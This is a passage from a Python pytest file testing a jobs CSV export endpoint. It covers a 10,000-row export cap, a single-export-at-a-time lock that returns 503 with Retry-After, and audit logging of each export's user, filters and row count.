    """D-323: refused, never cut. One statement reads the jobs at the cap, however many there are."""
    ran = counted_statements(monkeypatch)
    monkeypatch.setattr(sys.modules[__name__], "JOBS", joblog.EXPORT_MAX)
    student = many(db, {})
    token = session_for(people[2])
    assert joblog.EXPORT_MAX == 10_000
    reply = client.get("/api/jobs.csv", headers=bearer(token))
    assert (reply.status_code, len(rows_of(reply.content))) == (200, 10_001)
    assert len([query for query in ran if re.search("jobs|attempts|job_state_history|problems", query)]) == 1
    extra = store(people[0])
    refused = client.get("/api/jobs.csv", headers=bearer(token))
    assert (refused.status_code, refused.json()) == (400, {"error": joblog.TOO_MANY})
    assert client.get(f"/api/jobs.csv?user_id={student}", headers=bearer(token)).status_code == 200
    assert extra.job_id > joblog.EXPORT_MAX


def test_one_export_at_a_time(client, people, monkeypatch):
    """The next one gets 503 with Retry-After and reads nothing; the place is free again after an error too."""
    store(people[0])
    token = session_for(people[2])
    entered, go = threading.Event(), threading.Event()
    calls: list[int] = []
    real = joblog.read_jobs

    def held(*args: Any) -> Any:
        calls.append(1)
        entered.set()
        assert go.wait(10)
        return real(*args)

    monkeypatch.setattr(joblog, "read_jobs", held)
    with ThreadPoolExecutor(max_workers=1) as pool:
        first = pool.submit(client.get, "/api/jobs.csv", headers=bearer(token))
        assert entered.wait(10)
        second = client.get("/api/jobs.csv", headers=bearer(token))
        go.set()
        assert first.result(10).status_code == 200
    assert (second.status_code, second.json(), second.headers["retry-after"]) == (
        503, {"error": api.EXPORT_BUSY}, str(api.EXPORT_RETRY_AFTER_S))
    assert len(calls) == 1

    def broken(*_args: Any) -> Any:
        raise RuntimeError("the database went away")

    monkeypatch.setattr(joblog, "read_jobs", broken)
    assert client.get("/api/jobs.csv", headers=bearer(token)).status_code == 500
    monkeypatch.setattr(joblog, "read_jobs", real)
    assert client.get("/api/jobs.csv", headers=bearer(token)).status_code == 200


def test_each_export_is_logged_with_its_user_filters_and_rows(client, people, json_log):
    store(people[0], language="py")
    client.get(f"/api/jobs.csv?language=py&user_id={people[0]}", headers=bearer(session_for(people[2])))
    client.get("/api/jobs.csv?language=java", headers=bearer(session_for(people[2])))
    lines = [(line["user_id"], line["filters"], line["rows"]) for line in logged(json_log, "jobs_exported")]
    assert lines == [(people[2], {"language": "py", "user_id": people[0]}, 1), (people[2], {"language": "java"}, 0)]
